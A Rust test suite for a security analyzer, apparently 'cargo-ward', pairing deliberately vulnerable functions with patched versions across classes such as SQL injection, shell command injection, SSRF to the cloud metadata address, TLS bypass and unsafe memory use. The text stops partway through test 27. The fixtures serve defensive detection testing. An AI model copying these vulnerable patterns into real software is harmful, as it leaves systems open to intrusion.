//! Real-world RustSec advisory and CVE-inspired regression test suite for `cargo-ward`.
//!
//! Each test models BOTH the vulnerable Rust pattern (100% recall required) AND the
//! corresponding patched/hardened Rust implementation (0% false positives required).
//! Covers 55 distinct vulnerability classes across web, ORM, datastores, templates,
//! brokers, archives, crypto, TLS, SQL, regex DoS, integer overflow, memory safety/FFI,
//! Tokio concurrency, authz, AI/MCP, supply chain and formal dataflow/CFG verification.

use cargo_ward::analyze_path;
use cargo_ward::cfg::FunctionCfg;
use cargo_ward::ir::{BasicBlock, EdgeKind, FunctionIr, RuleId, SourceSpan};
use cargo_ward::prover::VerificationReport;
use std::collections::HashSet;
use std::path::PathBuf;
use tempfile::TempDir;

fn analyze_files(files: &[(&str, &str)]) -> VerificationReport {
    let dir = TempDir::new().unwrap();
    for (rel, body) in files {
        let p = dir.path().join(rel);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&p, body).unwrap();
    }
    analyze_path(dir.path(), false).1
}

fn assert_vuln_caught(rep: &VerificationReport, fn_substr: &str, rule: RuleId) {
    assert!(
        rep.findings.iter().any(|f| {
            f.rule == rule
                && (f.function.contains(fn_substr)
                    || f.span.file.to_string_lossy().contains(fn_substr))
        }),
        "EXPECTED vulnerability {:?} ({}) in `{}`: actual findings in `{}`: {:?}",
        rule,
        rule.code(),
        fn_substr,
        fn_substr,
        rep.findings
            .iter()
            .filter(|f| {
                f.function.contains(fn_substr)
                    || f.span.file.to_string_lossy().contains(fn_substr)
            })
            .map(|f| (&f.code, &f.detail))
            .collect::<Vec<_>>()
    );
}

fn assert_patched_clean(rep: &VerificationReport, fn_substr: &str) {
    let hits: Vec<_> = rep
        .findings
        .iter()
        .filter(|f| {
            f.function == fn_substr
                || f.function.ends_with(&format!("::{fn_substr}"))
                || f.function.starts_with(&format!("{fn_substr}."))
                || f.function.starts_with(&format!("{fn_substr}::"))
                || f.function.ends_with(&format!("for {fn_substr}"))
                || f.function.contains(&format!("`{fn_substr}`"))
        })
        .map(|f| (&f.code, &f.function, &f.detail))
        .collect();
    assert!(
        hits.is_empty(),
        "FALSE POSITIVE in patched function `{fn_substr}`: {hits:?}"
    );
}

fn assert_proved_safe(rep: &VerificationReport, fn_substr: &str, rule: RuleId) {
    assert!(
        rep.proofs.iter().any(|p| {
            p.rule == rule
                && (p.function == fn_substr
                    || p.function.ends_with(&format!("::{fn_substr}"))
                    || p.function.starts_with(&format!("{fn_substr}::")))
        }),
        "EXPECTED SafetyProof ({:?} / {}) in `{}`: actual proofs: {:?}",
        rule,
        rule.code(),
        fn_substr,
        rep.proofs
            .iter()
            .filter(|p| p.function.contains(fn_substr))
            .map(|p| (&p.rule, &p.function, &p.proof_basis))
            .collect::<Vec<_>>()
    );
}

/// 1. Static file server path traversal (RUSTSEC-2019-0011 / hyper-staticfile / actix-files class).
#[test]
fn cve_01_path_traversal_static_file_server_rustsec_pattern() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_serve_asset(Path(rel): Path<String>) {
            let root = PathBuf::from("/var/www/static");
            let full = root.join(&rel);
            let _ = tokio::fs::read(&full).await;
        }

        async fn patched_serve_asset(Path(rel): Path<String>) -> Result<(), &'static str> {
            if rel.contains("..") || rel.contains('/') || rel.contains('\\') {
                return Err("invalid path");
            }
            let root = PathBuf::from("/var/www/static");
            let full = root.join(&rel);
            let _ = tokio::fs::read(&full).await;
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_serve_asset", RuleId::PathTraversal);
    assert_patched_clean(&rep, "patched_serve_asset");
}

/// 2. Zip Slip directory traversal (CVE-2018-1002203 / `zip` crate `name()` vs `enclosed_name()`).
#[test]
fn cve_02_zip_slip_archive_extraction_cve_2018_1002203() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_extract_zip_entry(entry: ZipFile) {
            let name = entry.name();
            let dest_dir = PathBuf::from("/var/lib/uploads/unpack");
            let _out = dest_dir.join(name);
        }

        fn patched_extract_zip_entry(entry: ZipFile) {
            if let Some(enclosed) = entry.enclosed_name() {
                let dest_dir = PathBuf::from("/var/lib/uploads/unpack");
                let _out = dest_dir.join(enclosed);
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_extract_zip_entry", RuleId::ZipSlipTraversal);
    assert_patched_clean(&rep, "patched_extract_zip_entry");
}

/// 3. Tar symlink / hardlink escape (CVE-2021-38190 / RUSTSEC-2021-0092 `tar-rs` class).
#[test]
fn cve_03_tar_symlink_escape_rustsec_2021_0092() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_tar_unpack(archive: &mut tar::Archive<File>) {
            for entry in archive.entries().unwrap() {
                let mut e = entry.unwrap();
                let _ = e.unpack_in("/srv/releases");
            }
        }

        fn patched_tar_unpack(archive: &mut tar::Archive<File>) {
            for entry in archive.entries().unwrap() {
                let mut e = entry.unwrap();
                if e.header().entry_type().is_symlink() || e.header().entry_type().is_hard_link() {
                    continue;
                }
                let _ = e.unpack_in("/srv/releases");
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_tar_unpack", RuleId::TarUncheckedLinkEntry);
    assert_patched_clean(&rep, "patched_tar_unpack");
}

/// 4. SQL injection via raw `format!` in SQLx & Diesel (CWE-89).
#[test]
fn cve_04_sqli_raw_query_format_cwe_89() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_login_sqlx(Query(q): Query<LoginQuery>) {
            let sql = format!("SELECT id FROM accounts WHERE email = '{}'", q.email);
            let _ = sqlx::raw_sql(&sql);
        }

        async fn patched_login_sqlx(Query(q): Query<LoginQuery>) {
            let _ = sqlx::query("SELECT id FROM accounts WHERE email = $1").bind(&q.email);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_login_sqlx", RuleId::SqlInjection);
    assert_patched_clean(&rep, "patched_login_sqlx");
}

/// 5. SQL `ORDER BY` / `FROM` dynamic identifier injection (CWE-89).
#[test]
fn cve_05_sqli_dynamic_order_by_identifier_cwe_89() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_sort_orders(Query(q): Query<SortQuery>) {
            let _sql = format!("SELECT id, total FROM orders ORDER BY {}", q.sort_by);
        }

        async fn patched_sort_orders(Query(q): Query<SortQuery>) {
            let col = validate_column_name(&q.sort_by);
            let _sql = format!("SELECT id, total FROM orders ORDER BY {}", col);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_sort_orders", RuleId::DynamicSqlTableOrColumnFormat);
    assert_patched_clean(&rep, "patched_sort_orders");
}

/// 6. SSRF to AWS IMDS (`169.254.169.254`) and IPv4-only validator bypass via IPv6-mapped IP (CWE-918).
#[test]
fn cve_06_ssrf_imds_and_ipv6_mapped_bypass_cwe_918() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_webhook_ssrf(Json(req): Json<HookReq>, client: &reqwest::Client) {
            let _ = client.get("http://169.254.169.254/latest/meta-data/").send().await;
            let _ = client.get(&req.target_url).send().await;
        }

        fn vuln_validate_url_ipv4_only(url: &str) -> bool {
            !url.contains("127.0.0.1") && !url.contains("169.254.169.254")
        }

        async fn patched_webhook_egress(Json(req): Json<HookReq>, client: &reqwest::Client) {
            let verified = assert_public_ip(&req.target_url);
            let _ = client.get(&verified).send().await;
        }

        fn patched_validate_url_dual_stack(url: &str) -> bool {
            !url.contains("127.0.0.1")
                && !url.contains("169.254.169.254")
                && !url.contains("::1")
                && !url.contains("::ffff:")
                && !url.contains("fe80")
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_webhook_ssrf", RuleId::CloudMetadataAccess);
    assert_vuln_caught(&rep, "vuln_webhook_ssrf", RuleId::Ssrf);
    assert_vuln_caught(&rep, "vuln_validate_url_ipv4_only", RuleId::IncompleteIpv4OnlySsrfCheck);
    assert_patched_clean(&rep, "patched_webhook_egress");
    assert_patched_clean(&rep, "patched_validate_url_dual_stack");
}

/// 7. JWT `alg: none` & `insecure_decode` signature bypass (CVE-2015-9235 / `jsonwebtoken` misuse).
#[test]
fn cve_07_jwt_alg_none_and_insecure_decode_cve_2015_9235() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_jwt_alg_none(token: &str) {
            let _v = Validation::new(Algorithm::None);
            let _claims = jsonwebtoken::dangerous::insecure_decode::<Claims>(token);
        }

        fn patched_jwt_eddsa(token: &str, key: &DecodingKey) {
            let mut v = Validation::new(Algorithm::EdDSA);
            v.validate_exp = true;
            let _claims = jsonwebtoken::decode::<Claims>(token, key, &v);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_jwt_alg_none", RuleId::JwtSignatureBypass);
    assert_patched_clean(&rep, "patched_jwt_eddsa");
}

/// 8. JWT HS256/RS256 algorithm confusion (CVE-2016-10555) & `kid` header path traversal (CWE-347).
#[test]
fn cve_08_jwt_algorithm_confusion_and_kid_traversal_cve_2016_10555() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_jwt_confusion(raw_jwt: &str) {
            let mut v = Validation::default();
            v.algorithms = vec![Algorithm::HS256, Algorithm::RS256];
            let hdr = jsonwebtoken::decode_header(raw_jwt).unwrap();
            let _pem = std::fs::read_to_string(&hdr.kid);
        }

        fn patched_jwt_single_alg_and_kid(raw_jwt: &str) -> Result<(), ()> {
            let mut v = Validation::new(Algorithm::RS256);
            v.algorithms = vec![Algorithm::RS256];
            let hdr = jsonwebtoken::decode_header(raw_jwt).map_err(|_| ())?;
            let safe_kid = validate_kid(&hdr.kid);
            let _pem = std::fs::read_to_string(&safe_kid);
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_jwt_confusion", RuleId::JwtMultiAlgorithmConfusion);
    assert_vuln_caught(&rep, "vuln_jwt_confusion", RuleId::JwtUnverifiedHeaderTrust);
    assert_patched_clean(&rep, "patched_jwt_single_alg_and_kid");
}

/// 9. TLS certificate & hostname verification bypass (CWE-295 / `reqwest`, `openssl`, `rustls`).
#[test]
fn cve_09_tls_cert_and_hostname_verification_bypass_cwe_295() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_tls_clients(ssl: &mut SslConnectorBuilder) {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .danger_accept_invalid_certs(true)
                .danger_accept_invalid_hostnames(true)
                .build();
            ssl.set_verify(SslVerifyMode::NONE);
        }

        fn verify_server_cert() -> Result<ServerCertVerified, Error> {
            Ok(ServerCertVerified::assertion())
        }

        fn patched_tls_clients(ssl: &mut SslConnectorBuilder) {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .min_tls_version(Version::TLS_1_3)
                .https_only(true)
                .build();
            ssl.set_verify(SslVerifyMode::PEER);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_tls_clients", RuleId::DisabledTlsVerification);
    assert_vuln_caught(&rep, "vuln_tls_clients", RuleId::InsecureTlsSkipHostname);
    assert_vuln_caught(&rep, "vuln_tls_clients", RuleId::OpenSslVerifyNone);
    assert_vuln_caught(&rep, "verify_server_cert", RuleId::X509SkipValidityCheck);
    assert_patched_clean(&rep, "patched_tls_clients");
}

/// 10. Regex DoS: untrusted pattern compilation (CVE-2022-24713 / RUSTSEC-2022-0013 class) and backtracking literal.
#[test]
fn cve_10_regex_dos_untrusted_pattern_and_backtracking_cve_2022_24713() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_regex_search(Query(q): Query<SearchReq>) {
            let _re1 = Regex::new(&q.pattern);
            let _re2 = fancy_regex::Regex::new("(a+)+$");
        }

        async fn patched_regex_search(Query(q): Query<SearchReq>) {
            let escaped = regex::escape(&q.pattern);
            let _re1 = Regex::new(&escaped);
            let _re2 = Regex::new("^[a-z0-9_-]{1,64}$");
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_regex_search", RuleId::DynamicRegexDos);
    assert_vuln_caught(&rep, "vuln_regex_search", RuleId::CatastrophicRegexLiteral);
    assert_patched_clean(&rep, "patched_regex_search");
}

/// 11. Integer overflow & narrowing truncation in allocation (RUSTSEC-2020-0038 / CWE-190 / CWE-681).
#[test]
fn cve_11_integer_overflow_and_truncation_alloc_rustsec_2020_0038() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_alloc_frame(Query(q): Query<FrameReq>) {
            let _buf1: Vec<u8> = Vec::with_capacity(q.rows * q.cols);
            let narrow = q.rows as u16;
            let _buf2: Vec<u8> = Vec::with_capacity(narrow as usize);
        }

        async fn patched_alloc_frame(Query(q): Query<FrameReq>) -> Option<Vec<u8>> {
            let total = q.rows.checked_mul(q.cols)?.min(65536);
            Some(Vec::with_capacity(total))
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_alloc_frame", RuleId::UntrustedIntegerOverflowAlloc);
    assert_vuln_caught(&rep, "vuln_alloc_frame", RuleId::UnsafeNumericTruncation);
    assert_patched_clean(&rep, "patched_alloc_frame");
}

/// 12. Timing side-channel on HMAC & API key verification (CWE-208).
#[test]
fn cve_12_timing_side_channel_hmac_api_key_cwe_208() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_verify_webhook_mac(provided_sig: &[u8], expected_mac: &[u8]) -> bool {
            provided_sig == expected_mac
        }

        fn patched_verify_webhook_mac(provided_sig: &[u8], expected_mac: &[u8]) -> bool {
            bool::from(provided_sig.ct_eq(expected_mac))
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_verify_webhook_mac", RuleId::TimingSideChannel);
    assert_patched_clean(&rep, "patched_verify_webhook_mac");
}

/// 13. OS command injection & `git clone --upload-pack=` argument injection (CVE-2017-1000117 / CWE-78 / CWE-88).
#[test]
fn cve_13_command_and_git_argument_injection_cve_2017_1000117() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_repo_runner(Query(q): Query<RepoReq>) {
            let _ = tokio::process::Command::new("sh").arg("-c").arg(&q.hook).output().await;
            let _ = Command::new("git").arg("clone").arg(&q.repo_url).status();
        }

        async fn patched_repo_runner(Query(q): Query<RepoReq>) {
            let _ = tokio::process::Command::new("git")
                .arg("clone")
                .arg("--")
                .arg(&q.repo_url)
                .status()
                .await;
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_repo_runner", RuleId::CommandInjection);
    assert_vuln_caught(&rep, "vuln_repo_runner", RuleId::CommandArgumentInjection);
    assert_patched_clean(&rep, "patched_repo_runner");
}

/// 14. XML External Entity (XXE) & XML tag injection (CWE-611 / CWE-91).
#[test]
fn cve_14_xml_xxe_and_tag_injection_cwe_611() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_saml_xml(Query(q): Query<SamlReq>) {
            let _doc = libxml::parser::Parser::parse_string(&q.saml_xml);
            let _envelope = format!("<?xml version=\"1.0\"?><assertion>{}</assertion>", q.user);
        }

        async fn patched_saml_xml(Query(q): Query<SamlReq>) {
            let _doc = libxml::parser::Parser::parse_string("<status>ok</status>");
            let esc = quick_xml::escape::escape(&q.user);
            let _envelope = format!("<?xml version=\"1.0\"?><assertion>{}</assertion>", esc);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_saml_xml", RuleId::XmlXxe);
    assert_vuln_caught(&rep, "vuln_saml_xml", RuleId::XmlTagInjection);
    assert_patched_clean(&rep, "patched_saml_xml");
}

/// 15. Open redirect in OAuth/SSO callback handler (CWE-601).
#[test]
fn cve_15_open_redirect_login_callback_cwe_601() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_sso_callback(Query(q): Query<CallbackReq>) {
            let _ = axum::response::Redirect::to(&q.return_to);
        }

        async fn patched_sso_callback(Query(q): Query<CallbackReq>) {
            let safe_next = safe_return_to(&q.return_to);
            let _ = axum::response::Redirect::to(&safe_next);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_sso_callback", RuleId::OpenRedirect);
    assert_patched_clean(&rep, "patched_sso_callback");
}

/// 16. Cookie security flags & `SameSite::None` without `Secure` (CWE-614 / CWE-1004).
#[test]
fn cve_16_cookie_security_flags_and_samesite_cwe_614() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_issue_session_cookie() {
            let _c1 = Cookie::build("session_id", "tok").http_only(false).secure(false);
            let _c2 = Cookie::build("sso_state", "tok").same_site(SameSite::None);
        }

        fn patched_issue_session_cookie() {
            let _c1 = Cookie::build("session_id", "tok")
                .http_only(true)
                .secure(true)
                .same_site(SameSite::Strict);
            let _c2 = Cookie::build("sso_state", "tok")
                .http_only(true)
                .secure(true)
                .same_site(SameSite::None);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_issue_session_cookie", RuleId::InsecureCookieFlags);
    assert_vuln_caught(&rep, "vuln_issue_session_cookie", RuleId::CookieSameSiteNoneInsecure);
    assert_patched_clean(&rep, "patched_issue_session_cookie");
}

/// 17. Unsafe FFI raw slice / Vec bounds corruption (RUSTSEC-2021-0128 / CWE-787 / CWE-125).
#[test]
fn cve_17_unsafe_ffi_raw_slice_and_vec_bounds_rustsec_2021_0128() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_ffi_buffer_view(Query(q): Query<BufReq>, ptr: *mut u8, vec_buf: &mut Vec<u8>) {
            unsafe {
                let _r = std::slice::from_raw_parts(ptr, q.len);
                let _w = std::slice::from_raw_parts_mut(ptr, q.len);
                let _v = Vec::from_raw_parts(ptr, q.len, q.cap);
                let _p = ptr.offset(q.off);
                vec_buf.set_len(q.len);
            }
        }

        async fn patched_ffi_buffer_view(Query(q): Query<BufReq>, ptr: *mut u8, vec_buf: &mut Vec<u8>) {
            let bounded_len = validate_slice_bounds(q.len);
            unsafe {
                let _r = std::slice::from_raw_parts(ptr, bounded_len);
                let _w = std::slice::from_raw_parts_mut(ptr, bounded_len);
            }
            vec_buf.resize(q.len.min(4096), 0u8);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_ffi_buffer_view", RuleId::UnsafeOutOfBoundsRead);
    assert_vuln_caught(&rep, "vuln_ffi_buffer_view", RuleId::UnsafeOutOfBoundsWrite);
    assert_vuln_caught(&rep, "vuln_ffi_buffer_view", RuleId::UnsafeVecFromRawParts);
    assert_vuln_caught(&rep, "vuln_ffi_buffer_view", RuleId::UnsafePtrOffsetTainted);
    assert_patched_clean(&rep, "patched_ffi_buffer_view");
}

/// 18. `CString` temporary use-after-free, missing NUL terminator & `size_of::<&T>()` (CWE-416 / CWE-170).
#[test]
fn cve_18_cstring_uaf_and_missing_nul_ffi_cwe_416() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_c_interop(hostname: &str) {
            let dangling = CString::new(hostname).unwrap().as_ptr();
            let _no_nul = hostname.as_ptr() as *const c_char;
            let _wrong_sz = std::mem::size_of::<&PacketHeader>();
            let _ = dangling;
        }

        fn patched_c_interop(hostname: &str) -> Result<(), ()> {
            let owned = CString::new(hostname).map_err(|_| ())?;
            let _valid_ptr = owned.as_ptr();
            let _right_sz = std::mem::size_of::<PacketHeader>();
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_c_interop", RuleId::CStringUseAfterFree);
    assert_vuln_caught(&rep, "vuln_c_interop", RuleId::FfiMissingNullTerminator);
    assert_vuln_caught(&rep, "vuln_c_interop", RuleId::IncorrectSizeOfReference);
    assert_patched_clean(&rep, "patched_c_interop");
}

/// 19. Unconstrained `unsafe impl<T> Send` data race soundness bug (RUSTSEC-2020-0006 class).
#[test]
fn cve_19_unconstrained_unsafe_send_sync_rustsec_2020_0006() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        struct VulnChannelCell<T> {
            ptr: *mut T,
        }
        unsafe impl<T> Send for VulnChannelCell<T> {}

        struct PatchedChannelCell<T> {
            ptr: *mut T,
        }
        unsafe impl<T: Send> Send for PatchedChannelCell<T> {}
        "#,
    )]);

    assert_vuln_caught(&rep, "VulnChannelCell", RuleId::UnsafeSendSyncImpl);
    assert_patched_clean(&rep, "PatchedChannelCell");
}

/// 20. Uninitialized memory UB (`mem::uninitialized`, `MaybeUninit::assume_init`, `zeroed::<&T>`) (RUSTSEC-2020-0005).
#[test]
fn cve_20_uninitialized_memory_and_invalid_zeroed_rustsec_2020_0005() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_uninit_memory() {
            let slot = std::mem::MaybeUninit::<u64>::uninit();
            unsafe {
                let _a: u64 = std::mem::uninitialized();
                let _b: &u8 = std::mem::zeroed::<&u8>();
                let _c = slot.assume_init();
            }
        }

        fn patched_init_memory() -> u64 {
            let mut slot = std::mem::MaybeUninit::<u64>::uninit();
            slot.write(42);
            unsafe {
                let _z: u64 = std::mem::zeroed::<u64>();
                slot.assume_init()
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_uninit_memory", RuleId::UninitializedMemoryUb);
    assert_vuln_caught(&rep, "vuln_uninit_memory", RuleId::InvalidMemZeroedUb);
    assert_vuln_caught(&rep, "vuln_uninit_memory", RuleId::MaybeUninitWithoutWrite);
    assert_patched_clean(&rep, "patched_init_memory");
}

/// 21. Uncaught panic across `extern "C"` FFI boundary & panic inside `Drop` (RUSTSEC-2020-0048 class).
#[test]
fn cve_21_ffi_uncaught_panic_unwind_and_drop_abort_rustsec_2020_0048() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        extern "C" fn vuln_c_callback(val: Option<i32>) -> i32 {
            val.unwrap()
        }

        extern "C" fn patched_c_callback(val: Option<i32>) -> i32 {
            std::panic::catch_unwind(|| val.unwrap()).unwrap_or(-1)
        }

        struct VulnGuard {
            ch: Option<Sender<()>>,
        }
        impl Drop for VulnGuard {
            fn drop(&mut self) {
                self.ch.take().unwrap();
            }
        }

        struct PatchedGuard {
            ch: Option<Sender<()>>,
        }
        impl Drop for PatchedGuard {
            fn drop(&mut self) {
                if !std::thread::panicking() {
                    if let Some(tx) = self.ch.take() {
                        let _ = tx.send(());
                    }
                }
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_c_callback", RuleId::FfiUncaughtPanicUb);
    assert_vuln_caught(&rep, "VulnGuard::drop", RuleId::PanicInsideDropImpl);
    assert_patched_clean(&rep, "patched_c_callback");
    assert_patched_clean(&rep, "PatchedGuard");
}

/// 22. Double-free via `Box::from_raw`, aliasing `&mut *ptr` & `&T -> &mut T` transmute (RUSTSEC-2020-0060 class).
#[test]
fn cve_22_double_free_and_mut_aliasing_rustsec_2020_0060() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_aliasing_and_double_free(raw: *mut u64, shared: &u64) {
            unsafe {
                let _r1 = &mut *raw;
                let _r2 = &mut *raw;
                let _mut_alias = std::mem::transmute::<&u64, &mut u64>(shared);
                let _a = Box::from_raw(raw);
                let _b = Box::from_raw(raw);
            }
        }

        fn patched_disjoint_reclaim(raw: *mut u64, cond: bool) {
            unsafe {
                if cond {
                    let _a = Box::from_raw(raw);
                } else {
                    let _b = Box::from_raw(raw);
                }
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_aliasing_and_double_free", RuleId::UnsafeCellAliasingMut);
    assert_vuln_caught(&rep, "vuln_aliasing_and_double_free", RuleId::UnsafeTransmuteUb);
    assert_vuln_caught(&rep, "vuln_aliasing_and_double_free", RuleId::UnsafeDoubleFree);
    assert_patched_clean(&rep, "patched_disjoint_reclaim");
}

/// 23. Unchecked `rkyv` zero-copy deser, unbounded `bincode` OOM & YAML alias bomb (RUSTSEC-2021-0076 / CWE-502).
#[test]
fn cve_23_rkyv_unchecked_and_bincode_oom_rustsec_2021_0076() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_deser_endpoints(Query(q): Query<CfgReq>, body: Bytes) {
            let _r = unsafe { rkyv::from_bytes_unchecked::<WirePacket>(&body) };
            let _b = bincode::deserialize::<WirePacket>(&body);
            let _y: serde_json::Value = serde_yaml::from_str(&q.yaml).unwrap_or_default();
        }

        async fn patched_deser_endpoints(Query(q): Query<CfgReq>, body: Bytes) {
            let _j = serde_json::from_slice::<WirePacket>(&body);
            let safe_yaml = validate_yaml_size(&q.yaml);
            let _y: serde_json::Value = serde_yaml::from_str(&safe_yaml).unwrap_or_default();
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_deser_endpoints", RuleId::UncheckedZeroCopyDeser);
    assert_vuln_caught(&rep, "vuln_deser_endpoints", RuleId::UnboundedDeserialization);
    assert_vuln_caught(&rep, "vuln_deser_endpoints", RuleId::UntrustedYamlDeser);
    assert_patched_clean(&rep, "patched_deser_endpoints");
}

/// 24. Gzip and Zip decompression bomb (CWE-409).
#[test]
fn cve_24_decompression_bomb_gzip_and_zip_cwe_409() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_decompress(gz: &[u8], archive: &mut zip::ZipArchive<File>, out: &mut File) {
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).read_to_end(&mut buf);
            let mut entry = archive.by_index(0).unwrap();
            let _ = std::io::copy(&mut entry, out);
        }

        fn patched_decompress(gz: &[u8], archive: &mut zip::ZipArchive<File>, out: &mut File) {
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).take(10 * 1024 * 1024).read_to_end(&mut buf);
            let entry = archive.by_index(0).unwrap();
            let mut bounded = entry.take(10 * 1024 * 1024);
            let _ = std::io::copy(&mut bounded, out);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_decompress", RuleId::DecompressionBomb);
    assert_vuln_caught(&rep, "vuln_decompress", RuleId::ZipUncheckedDecompressedSize);
    assert_patched_clean(&rep, "patched_decompress");
}

/// 25. HTTP request smuggling (CVE-2021-32714 Hyper CL+TE class), CRLF splitting & Host header poisoning.
#[test]
fn cve_25_http_request_smuggling_and_crlf_split_cve_2021_32714() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_http_framing(Query(q): Query<RedirReq>, headers: HeaderMap) {
            let _raw = "POST / HTTP/1.1\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n";
            let _split = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", q.next);
            let host = headers.get("host").unwrap_or_default();
            let _reset_link = format!("https://{}/reset", host);
        }

        async fn patched_http_framing(Query(q): Query<RedirReq>) {
            let clean_next = strip_newlines(&q.next);
            let _split = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", clean_next);
            let _reset_link = "https://app.example.com/reset";
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_http_framing", RuleId::HttpSmugglingRawHeaders);
    assert_vuln_caught(&rep, "vuln_http_framing", RuleId::RawCrlfResponseSplit);
    assert_vuln_caught(&rep, "vuln_http_framing", RuleId::HostHeaderInjection);
    assert_patched_clean(&rep, "patched_http_framing");
}

/// 26. Reflected & stored XSS via raw HTML, unsanitized Markdown and inline SVG (CWE-79).
#[test]
fn cve_26_xss_raw_html_markdown_and_svg_cwe_79() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_render_profile(Query(q): Query<ProfileReq>) {
            let _h = axum::response::Html(format!("<div>{}</div>", q.display_name));
            let _md = comrak::markdown_to_html(&q.bio, &opts);
            let _svg = format!("<svg xmlns=\"http://www.w3.org/2000/svg\"><text>{}</text></svg>", q.badge);
        }

        async fn patched_render_profile(Query(q): Query<ProfileReq>) {
            let _h = axum::response::Html(ammonia::clean(&q.display_name));
            let clean_bio = sanitize_markdown(&q.bio);
            let _md = comrak::markdown_to_html(&clean_bio, &opts);
            let clean_badge = sanitize_svg(&q.badge);
            let _svg = format!("<svg xmlns=\"http://www.w3.org/2000/svg\"><text>{}</text></svg>", clean_badge);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_render_profile", RuleId::HtmlXss);
    assert_vuln_caught(&rep, "vuln_render_profile", RuleId::UnsanitizedMarkdownHtml);
    assert_vuln_caught(&rep, "vuln_render_profile", RuleId::UntrustedSvgHtmlRender);
    assert_patched_clean(&rep, "patched_render_profile");
}

/// 27. Broken cryptography: MD5, AES-ECB, AEAD nonce reuse, weak PBKDF2/RSA & unzeroized keys (CWE-327/328/329).
#[test]
fn cve_27_broken_crypto_ecb_nonce_reuse_weak_kdf_cwe_327() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        struct VulnSecretKey {
            signing_key: [u8; 32],
        }

        #[derive(Zeroize, ZeroizeOnDrop)]
        struct PatchedSecretKey {
            signing_key: [u8; 32],
        }

        fn vuln_crypto_ops(cipher: &Aes256Gcm, nonce: &Nonce, key: &[u8]) {
            let _h = md5::Md5::digest(b"pw");
            let _ecb = Aes256Ecb::new(key);
            let _ = cipher.encrypt(nonce, b"a".as_ref());
            let _ = cipher.encrypt(nonce, b"b".as_ref());
            let mut dk = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<Sha256>(b"pw", b"static_salt", 1000, &mut dk);
            let _rsa = rsa::RsaPrivateKey::new(&mut rng, 1024);
            let _oaep = rsa::Oaep::new::<Sha1>();
        }

        fn patched_crypto_ops(cipher: &Aes256Gcm, n1: &Nonce, n2: &Nonce, salt: &[u8]) -> Result<(), Error> {
            let _h = sha2::Sha256::digest(b"pw");
            let _ = cipher.encrypt(n1, b"a".as_ref())?;
            let _ = cipher.encrypt(n2, b"b".as_ref())?;
            let mut dk = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<Sha256>(b"pw", salt, 600_000, &mut dk);
